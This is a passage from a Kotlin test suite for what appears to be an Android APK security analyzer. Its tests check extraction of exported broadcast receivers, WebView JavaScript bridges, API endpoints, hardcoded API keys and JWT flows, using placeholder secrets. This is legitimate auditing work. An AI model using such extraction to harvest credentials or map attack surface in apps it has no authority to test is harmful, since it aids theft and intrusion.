                            ImmutableInstruction21t(Opcode.IF_EQZ, 5, 7),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 4, 2, 3, 4, 5, 0, api33Ref),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 5, 2, 3, 4, 0, 0, ctxReg4),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 1)
                        ),
                        null, null
                    )
                )
            )
        )

        val api33Class = ImmutableClassDef(
            "Lcompat/ZApi33Impl;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcompat/ZApi33Impl;", "registerReceiver",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Context;", null, null),
                        ImmutableMethodParameter("Landroid/content/BroadcastReceiver;", null, null),
                        ImmutableMethodParameter("Landroid/content/IntentFilter;", null, null),
                        ImmutableMethodParameter("I", null, null)
                    ),
                    "Landroid/content/Intent;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        10, // params p0=v6(ctx), p1=v7(recv), p2=v8(filter), p3=v9(flags); range v0..v5
                        listOf(
                            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 0, 6),
                            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 1, 7),
                            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 2, 8),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
                            ImmutableInstruction12x(Opcode.MOVE, 5, 9),
                            ImmutableInstruction3rc(Opcode.INVOKE_VIRTUAL_RANGE, 0, 6, ctxReg5),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        val recvClass = ImmutableClassDef(
            "Lapp/MyReceiver;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;", null, null, null, null, null
        )

        val hostClass = ImmutableClassDef(
            "Lapp/HostService;", AccessFlags.PUBLIC.value, "Landroid/app/Service;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/HostService;", "registerAll", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        7, // this = v6
                        listOf(
                            // 1) Multi-hop compat wrapper with RECEIVER_NOT_EXPORTED (4)
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lapp/MyReceiver;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, myRecvInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Landroid/content/IntentFilter;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.app.INTERNAL")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, filterInitStr),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 4),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 4, 6, 0, 1, 3, 0, compatRef),

                            // 2) SDK_INT >= 33 explicit RECEIVER_EXPORTED (2) + legacy 2-arg fallback -> must merge to isExported=true
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Landroid/content/IntentFilter;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.app.PUBLIC_A")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 4, 2, 0, 0, 0, filterInitStr),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.app.PUBLIC_B")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 2, 0, 0, 0, filterAddAction),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 0, 4, 0, 0, ctxReg2),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 4, 6, 0, 4, 3, 0, ctxReg3),

                            // 3) Sticky query passing null receiver -> must be skipped
                            ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Landroid/content/IntentFilter;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("android.intent.action.BATTERY_CHANGED")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, filterInitStr),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 5, 1, 0, 0, ctxReg2),

                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classIndex = buildDexClasses(compatClass, api33Class, recvClass, hostClass)
        val hierarchy = classIndex.mapValues { it.value.superclass ?: "Ljava/lang/Object;" }

        val extractor = DynamicReceiverExtractor(testEngine(classIndex, hierarchy))
        extractor.preScanWrappers()
        for (cls in classIndex.values) extractor.process(cls, emptyMap())

        val results = extractor.getResults()
        assertThat(results).hasSize(2)

        val internalRec = results.first { it.actions == listOf("com.app.INTERNAL") }
        assertThat(internalRec.isExported).isFalse()
        assertThat(internalRec.receiverClass).isEqualTo("Lapp/MyReceiver;")
        assertThat(internalRec.registeringClass).isEqualTo("Lapp/HostService;")

        val publicRec = results.first { it.actions == listOf("com.app.PUBLIC_A", "com.app.PUBLIC_B") }
        assertThat(publicRec.isExported).isTrue()
        assertThat(publicRec.receiverClass).isEqualTo("Lapp/MyReceiver;")
    }

    @Test
    fun `WebViewBridgeExtractor links addJavascriptInterface, inherits superclass methods, and retains unmatched bridges`() {
        val jsAnn = ImmutableAnnotation(AnnotationVisibility.RUNTIME, "Landroid/webkit/JavascriptInterface;", null)
        val childInit = ImmutableMethodReference("Lapp/ChildBridge;", "<init>", emptyList(), "V")
        val addJsRef = ImmutableMethodReference(
            "Landroid/webkit/WebView;", "addJavascriptInterface",
            listOf("Ljava/lang/Object;", "Ljava/lang/String;"), "V"
        )

        val baseBridge = ImmutableClassDef(
            "Lapp/BaseBridge;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/BaseBridge;", "baseCall",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, setOf(jsAnn), null, null
                )
            )
        )
        val childBridge = ImmutableClassDef(
            "Lapp/ChildBridge;", AccessFlags.PUBLIC.value, "Lapp/BaseBridge;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/ChildBridge;", "childCall",
                    listOf(ImmutableMethodParameter("I", null, null)),
                    "V", AccessFlags.PUBLIC.value, setOf(jsAnn), null, null
                )
            )
        )
        val unmatchedBridge = ImmutableClassDef(
            "Lapp/UnmatchedBridge;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/UnmatchedBridge;", "orphanCall", emptyList(),
                    "V", AccessFlags.PUBLIC.value, setOf(jsAnn), null, null
                )
            )
        )
        val webHost = ImmutableClassDef(
            "Lapp/WebHost;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/WebHost;", "setup",
                    listOf(ImmutableMethodParameter("Landroid/webkit/WebView;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4, // locals v0,v1; this=v2, webView=v3
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lapp/ChildBridge;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, childInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("nativeApp")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 0, 1, 0, 0, addJsRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classIndex = buildDexClasses(baseBridge, childBridge, unmatchedBridge, webHost)
        val hierarchy = classIndex.mapValues { it.value.superclass ?: "Ljava/lang/Object;" }

        val extractor = WebViewBridgeExtractor(testEngine(classIndex, hierarchy))
        for (cls in classIndex.values) extractor.preScanJavascriptInterfaces(cls)
        for (cls in classIndex.values) extractor.process(cls, emptyMap())

        val results = extractor.getResults()
        assertThat(results).hasSize(2)

        val linked = results.first { it.jsObjectName == "nativeApp" }
        assertThat(linked.bridgeClass).isEqualTo("Lapp/ChildBridge;")
        assertThat(linked.hostClass).isEqualTo("Lapp/WebHost;")
        assertThat(linked.exposedMethods).containsExactly("baseCall(String)", "childCall(int)").inOrder()

        val unmatched = results.first { it.jsObjectName == null }
        assertThat(unmatched.bridgeClass).isEqualTo("Lapp/UnmatchedBridge;")
        assertThat(unmatched.exposedMethods).containsExactly("orphanCall()")
    }

    @Test
    fun `UrlExtractor resolves abstract and SharedPreferences baseUrl getters, @Url call sites, String format URLs, and sink API keys`() {
        val getAnn = { p: String ->
            ImmutableAnnotation(
                AnnotationVisibility.RUNTIME, "Lretrofit2/http/GET;",
                setOf(ImmutableAnnotationElement("value", ImmutableStringEncodedValue(p)))
            )
        }
        val postAnn = ImmutableAnnotation(AnnotationVisibility.RUNTIME, "Lretrofit2/http/POST;", null)
        val urlParamAnn = ImmutableAnnotation(AnnotationVisibility.RUNTIME, "Lretrofit2/http/Url;", null)
        val queryApiKeyAnn = ImmutableAnnotation(
            AnnotationVisibility.RUNTIME, "Lretrofit2/http/Query;",
            setOf(ImmutableAnnotationElement("value", ImmutableStringEncodedValue("apikey")))
        )

        // Abstract base getter + concrete subclass reading instance field initialized in <init>
        val baseSource = ImmutableClassDef(
            "Lapp/BaseSource;", AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/BaseSource;", "getBaseUrl", emptyList(), "Ljava/lang/String;",
                    AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, null, null, null
                )
            )
        )
        val regionUrlField = ImmutableFieldReference("Lapp/RegionSource;", "url", "Ljava/lang/String;")
        val regionSource = ImmutableClassDef(
            "Lapp/RegionSource;", AccessFlags.PUBLIC.value, "Lapp/BaseSource;", null, null, null,
            listOf(ImmutableField("Lapp/RegionSource;", "url", "Ljava/lang/String;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lapp/RegionSource;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        2, // v0 local, v1 this
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("https://region.example.com/")),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 1, regionUrlField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lapp/RegionSource;", "getBaseUrl", emptyList(), "Ljava/lang/String;",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2, // v0 local, v1 this
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 1, regionUrlField),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        // SharedPreferences.getString("instance", "https://prefs.example.com/") default-URL getter
        val spGetString = ImmutableMethodReference(
            "Landroid/content/SharedPreferences;", "getString",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val prefsSource = ImmutableClassDef(
            "Lapp/PrefsSource;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/PrefsSource;", "getDefaultUrl",
                    listOf(ImmutableMethodParameter("Landroid/content/SharedPreferences;", null, null)),
                    "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4, // v0,v1 locals; v2=this, v3=prefs
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("instance")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("https://prefs.example.com/")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 3, 0, 1, 0, 0, spGetString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        // Retrofit interfaces
        val regionApi = ImmutableClassDef(
            "Lapp/RegionApi;", AccessFlags.PUBLIC.value or AccessFlags.INTERFACE.value or AccessFlags.ABSTRACT.value,
            "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/RegionApi;", "status", emptyList(), "Ljava/lang/Object;",
                    AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, setOf(getAnn("v1/status")), null, null
                )
            )
        )
        val prefsApi = ImmutableClassDef(
            "Lapp/PrefsApi;", AccessFlags.PUBLIC.value or AccessFlags.INTERFACE.value or AccessFlags.ABSTRACT.value,
            "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/PrefsApi;", "feed",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", setOf(queryApiKeyAnn), null)),
                    "Ljava/lang/Object;",
                    AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, setOf(getAnn("v2/feed")), null, null
                )
            )
        )
        val dynamicApi = ImmutableClassDef(
            "Lapp/DynamicApi;", AccessFlags.PUBLIC.value or AccessFlags.INTERFACE.value or AccessFlags.ABSTRACT.value,
            "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/DynamicApi;", "postToken",
                    listOf(ImmutableMethodParameter("Lokhttp3/HttpUrl;", setOf(urlParamAnn), null)),
                    "Ljava/lang/Object;",
                    AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, setOf(postAnn), null, null
                )
            )
        )

        val rbBaseUrl = ImmutableMethodReference(
            "Lretrofit2/Retrofit\$Builder;", "baseUrl", listOf("Ljava/lang/String;"), "Lretrofit2/Retrofit\$Builder;"
        )
        val rbBuild = ImmutableMethodReference("Lretrofit2/Retrofit\$Builder;", "build", emptyList(), "Lretrofit2/Retrofit;")
        val rCreate = ImmutableMethodReference("Lretrofit2/Retrofit;", "create", listOf("Ljava/lang/Class;"), "Ljava/lang/Object;")
        val baseGetUrlRef = ImmutableMethodReference("Lapp/BaseSource;", "getBaseUrl", emptyList(), "Ljava/lang/String;")
        val prefsGetUrlRef = ImmutableMethodReference(
            "Lapp/PrefsSource;", "getDefaultUrl", listOf("Landroid/content/SharedPreferences;"), "Ljava/lang/String;"
        )
        val prefsFeedRef = ImmutableMethodReference("Lapp/PrefsApi;", "feed", listOf("Ljava/lang/String;"), "Ljava/lang/Object;")
        val dynPostRef = ImmutableMethodReference("Lapp/DynamicApi;", "postToken", listOf("Lokhttp3/HttpUrl;"), "Ljava/lang/Object;")
        val hbInit = ImmutableMethodReference("Lokhttp3/HttpUrl\$Builder;", "<init>", emptyList(), "V")
        val hbSegs = ImmutableMethodReference(
            "Lokhttp3/HttpUrl\$Builder;", "addPathSegments", listOf("Ljava/lang/String;"), "Lokhttp3/HttpUrl\$Builder;"
        )
        val hbBuild = ImmutableMethodReference("Lokhttp3/HttpUrl\$Builder;", "build", emptyList(), "Lokhttp3/HttpUrl;")
        val strFormat = ImmutableMethodReference(
            "Ljava/lang/String;", "format", listOf("Ljava/lang/String;", "[Ljava/lang/Object;"), "Ljava/lang/String;"
        )
        val urlInit = ImmutableMethodReference("Ljava/net/URL;", "<init>", listOf("Ljava/lang/String;"), "V")

        val clientClass = ImmutableClassDef(
            "Lapp/Client;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                // Builder 1: links RegionApi via abstract BaseSource.getBaseUrl()
                ImmutableMethod(
                    "Lapp/Client;", "buildRegion",
                    listOf(ImmutableMethodParameter("Lapp/BaseSource;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5, // v0..v2 locals, v3=this, v4=baseSource
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lretrofit2/Retrofit\$Builder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, baseGetUrlRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, rbBaseUrl),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, rbBuild),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_CLASS, 2, ImmutableTypeReference("Lapp/RegionApi;")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 2, 0, 0, 0, rCreate),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Builder 2: links PrefsApi via SharedPreferences.getString default getter
                ImmutableMethod(
                    "Lapp/Client;", "buildPrefs",
                    listOf(
                        ImmutableMethodParameter("Lapp/PrefsSource;", null, null),
                        ImmutableMethodParameter("Landroid/content/SharedPreferences;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v2 locals, v3=this, v4=prefsSource, v5=sp
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lretrofit2/Retrofit\$Builder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 5, 0, 0, 0, prefsGetUrlRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, rbBaseUrl),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, rbBuild),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_CLASS, 2, ImmutableTypeReference("Lapp/PrefsApi;")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 2, 0, 0, 0, rCreate),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Call sites: sink API key (valid + rejected noise), @Url HttpUrl.Builder, String.format -> URL.<init>
                ImmutableMethod(
                    "Lapp/Client;", "callAll",
                    listOf(
                        ImmutableMethodParameter("Lapp/PrefsApi;", null, null),
                        ImmutableMethodParameter("Lapp/DynamicApi;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        9, // v0..v4 locals; v5=this, v6=prefsApi, v7=dynamicApi, v8=dynamicId
                        listOf(
                            // Valid embedded public API key passed to @Query("apikey")
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("K9x7mQ2pR8vL4nW1")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 6, 0, 0, 0, 0, prefsFeedRef),
                            // Noise literal must be filtered out
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("placeholder_key")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 6, 0, 0, 0, 0, prefsFeedRef),

                            // @Url call site with HttpUrl.Builder path "auth/token"
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lokhttp3/HttpUrl\$Builder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, hbInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("auth/token")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, hbSegs),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, hbBuild),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 7, 1, 0, 0, 0, dynPostRef),

                            // String.format("https://fmt.example.com/%s/items/%s", ["v3", dynamicId]) -> URL.<init>
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("https://fmt.example.com/%s/items/%s")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("v3")),
                            ImmutableInstruction35c(Opcode.FILLED_NEW_ARRAY, 2, 2, 8, 0, 0, 0, ImmutableTypeReference("[Ljava/lang/Object;")),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 3, 0, 0, 0, strFormat),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/net/URL;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 4, 0, 0, 0, urlInit),

                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classIndex = buildDexClasses(baseSource, regionSource, prefsSource, regionApi, prefsApi, dynamicApi, clientClass)
        val extractor = UrlExtractor(testEngine(classIndex))
        extractor.fingerprintHttpLibraries()
        for (cls in classIndex.values) extractor.preScanRetrofitBuilders(cls)
        for (cls in classIndex.values) extractor.preScanRetrofitInterfaces(cls)
        for (cls in classIndex.values) extractor.process(cls, emptyMap())

        val endpoints = extractor.getResults()
        assertThat(endpoints.any { it.fullUrl == "https://region.example.com/v1/status" && it.httpMethod == "GET" }).isTrue()
        assertThat(endpoints.any { it.fullUrl == "https://prefs.example.com/v2/feed" && it.httpMethod == "GET" }).isTrue()
        assertThat(endpoints.any { it.sourceClass == "Lapp/DynamicApi;" && it.path == "auth/token" && it.httpMethod == "POST" }).isTrue()
        assertThat(endpoints.any { it.fullUrl == "https://fmt.example.com/v3/items/PLACEHOLDER" }).isTrue()

        val keys = extractor.getSinkDiscoveredKeys()
        assertThat(keys.map { it.value }).containsExactly("K9x7mQ2pR8vL4nW1")
        assertThat(keys.single().associatedUrls).containsExactly("https://prefs.example.com/v2/feed")
    }

    @Test
    fun `SensitiveStringFlowAnalyzer attributes secrets passed directly into Retrofit interface sinks`() {
        val jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0ZXN0In0.sig12345"
        val authCall = ImmutableMethodReference(
            "Lapp/AuthApi;", "fetch", listOf("Ljava/lang/String;"), "Ljava/lang/Object;"
        )
        val callerClass = ImmutableClassDef(
            "Lapp/AuthClient;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/AuthClient;", "run",
                    listOf(ImmutableMethodParameter("Lapp/AuthApi;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3, // v0 local, v1=this, v2=api
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference(jwt)),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 2, 0, 0, 0, 0, authCall),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classIndex = buildDexClasses(callerClass)
        val analyzer = SensitiveStringFlowAnalyzer(
            taintEngine = testEngine(classIndex),
            retrofitMethodUrls = mapOf(
                "Lapp/AuthApi;->fetch(Ljava/lang/String;)" to setOf("https://auth.example.com/v1/data")
            )
        )
        val flow = analyzer.analyze(setOf(jwt))
        assertThat(flow[jwt]).containsExactly("https://auth.example.com/v1/data")
    }

    @Test
    fun `IntentExtraExtractor propagates manifest-registered base extras and actions and scopes helper attribution to Intent APIs`() {
        val getIntent = ImmutableMethodReference("Landroid/app/Activity;", "getIntent", emptyList(), "Landroid/content/Intent;")
        val getStrExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val getAction = ImmutableMethodReference("Landroid/content/Intent;", "getAction", emptyList(), "Ljava/lang/String;")
        val strEquals = ImmutableMethodReference("Ljava/lang/String;", "equals", listOf("Ljava/lang/Object;"), "Z")
        val bundleGetStr = ImmutableMethodReference(
            "Landroid/os/Bundle;", "getString", listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )

        val baseAct = ImmutableClassDef(
            "Lapp/BaseAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/BaseAct;", "onCreate", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4, // v0..v2 locals, v3=this
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getIntent),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("base_token")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, getStrExtra),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, getAction),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.app.ACTION_BASE")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, strEquals),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        val childAct = ImmutableClassDef(
            "Lapp/ChildAct;", AccessFlags.PUBLIC.value, "Lapp/BaseAct;", null, null, null, null, null
        )
        val ipcHelper = ImmutableClassDef(
            "Lapp/IpcHelper;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lapp/IpcHelper;", "parse",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null),
                        ImmutableMethodParameter("Landroid/os/Bundle;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        3, // v0 local, v1=intent, v2=bundle
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("helper_intent_key")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, getStrExtra),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("fragment_arg")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 0, 0, 0, 0, bundleGetStr),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classIndex = buildDexClasses(baseAct, childAct, ipcHelper)
        val hierarchy = classIndex.mapValues { it.value.superclass ?: "Ljava/lang/Object;" }
        // BOTH BaseAct and ChildAct are declared in AndroidManifest.xml (mirrors BaseExtraActivity / InheritedChildActivity)
        val components = setOf("Lapp/BaseAct;", "Lapp/ChildAct;")

        val extractor = IntentExtraExtractor(testEngine(classIndex, hierarchy), components)
        for (cls in classIndex.values) extractor.process(cls, emptyMap())

        val helperMap = mapOf("Lapp/IpcHelper;" to setOf("app.ChildAct"))
        val resolvedExtras = extractor.resolveSuperclassExtras(helperMap)
        val resolvedActions = extractor.resolveComponentActions(helperMap)

        assertThat(resolvedExtras.filter { it.extraKey == "base_token" }.map { it.associatedComponent })
            .containsExactly("app.BaseAct", "app.ChildAct")
        assertThat(resolvedExtras.first { it.extraKey == "helper_intent_key" }.associatedComponent)
            .isEqualTo("app.ChildAct")
        // Bundle.getString inside a helper must NOT be misattributed as an Activity Intent extra
        assertThat(resolvedExtras.first { it.extraKey == "fragment_arg" }.associatedComponent)
            .isNull()

        assertThat(resolvedActions["app.BaseAct"]).contains("com.app.ACTION_BASE")
        assertThat(resolvedActions["app.ChildAct"]).contains("com.app.ACTION_BASE")
    }

    @Test
    fun `SecurityPatternDetector detects mutable or unflagged implicit PendingIntent and SslErrorHandler proceed`() {
        val intentInitAction = ImmutableMethodReference(
            "Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V"
        )
        val intentInitClass = ImmutableMethodReference(
            "Landroid/content/Intent;", "<init>", listOf("Landroid/content/Context;", "Ljava/lang/Class;"), "V"
        )
